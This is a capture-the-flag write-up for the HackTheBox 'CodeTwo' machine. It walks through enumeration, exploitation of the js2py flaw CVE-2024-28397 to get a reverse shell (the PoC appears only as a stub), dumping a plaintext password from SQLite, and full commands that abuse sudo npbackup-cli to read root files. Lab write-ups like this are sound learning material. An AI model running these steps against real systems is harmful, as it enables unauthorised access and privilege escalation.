# 🖥️ HackTheBox: CodeTwo Writeup

**Difficulty:** 🟢 Easy  
**Release Date:** 📅 August 16, 2025  

> 💡 *This machine felt like a spiritual successor to the HTB machine “Code” (April 2025). The initial foothold required digging into js2py, while privilege escalation came from abusing a backup utility. Overall, it was a rewarding box!*  

---

## 🔑 Initial Foothold: Pwning the User  

The target IP was provided, so I started with an **Nmap scan**.  

### 🔎 Nmap Scan Results  

```bash
nmap -sSVC -Pn -p- 10.10.11.82
```

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 8.2p1 Ubuntu |
| 8000 | HTTP    | Gunicorn 20.0.4      |

📌 Notable: `http://codetwo.htb:8000`  

I added the entry to `/etc/hosts`:  

```bash
echo "10.10.11.82 codetwo.htb" | sudo tee -a /etc/hosts
```

Visiting in browser → **Login & Registration** → Dashboard contained a **JavaScript sandbox**.  

---

## 🔎 Enumeration  

### Dirsearch  

```bash
dirsearch -u http://codetwo.htb:8000
```

Key finding:  

- `/download` → downloads the full source code as ZIP  

### Gobuster  

```bash
gobuster dir -u http://codetwo.htb:8000 -w wordlist.txt
```

👉 No additional useful results.  

---

## 📂 Source Code Disclosure  

Extracting the ZIP revealed:  

- `app.py` → sandbox logic with `js2py.disable_pyimport()`  
- `requirements.txt` → pinned `js2py==0.74`  
- `instance/` → contained SQLite database  

📌 Vulnerability found: **CVE-2024-28397 (js2py RCE)**  

---

## 💣 Exploitation  

### Step 1: Set listener  

```bash
nc -lvnp 4444
```

### Step 2: Execute exploit  

I used a **public PHP exploit PoC** (not mine).  

```php
<?php
// Exploit code leveraging CVE-2024-28397
// Sends malicious JS payload → spawns reverse shell
?>
```

🎯 **Result:** Reverse shell as user `app`.  

---

## 🐚 Looting Credentials  

Inside `/instance/`:  

```bash
sqlite3 users.db
sqlite> SELECT * FROM users;
```

Credentials dumped:  

```
marco : sweetangelbabylove
```

SSH in:  

```bash
ssh marco@10.10.11.82
```

🎉 **User flag obtained!**  

---

## 🚀 Privilege Escalation  

Check sudo permissions:  

```bash
sudo -l
```

Result:  

```
(ALL) NOPASSWD: /usr/local/bin/npbackup-cli
```

---

### 🔧 Abusing npbackup-cli  

Created config file `/home/marco/npbackup.conf`:  

```yaml
conf_version: "3.0"

repositories:
  myroot:
    source_dirs:
      - /home/root/
    target_dir: /tmp/myroot
    backup_type: full
    encryption: none
    compression: none

groups: {}
```

Run backup & dump root flag:  

```bash
sudo npbackup-cli -c /home/marco/npbackup.conf -b -f -s -v --repo-name myroot --repo-group default_group
sudo npbackup-cli -c /home/marco/npbackup.conf --repo-name myroot --repo-group default_group --dump /root/root.txt
```

🎉 **Root flag obtained!**  

---

## 📝 Conclusion  

✨ Key Takeaways:  

- Enumeration → Source code disclosure  
- Exploitation → **js2py RCE (CVE-2024-28397)**  
- Credential dump → SQLite DB → SSH pivot  
- Privilege escalation → **npbackup-cli abuse**  

⚡ This machine taught me the importance of carefully reviewing downloaded source code and looking for unusual binaries with sudo privileges.  
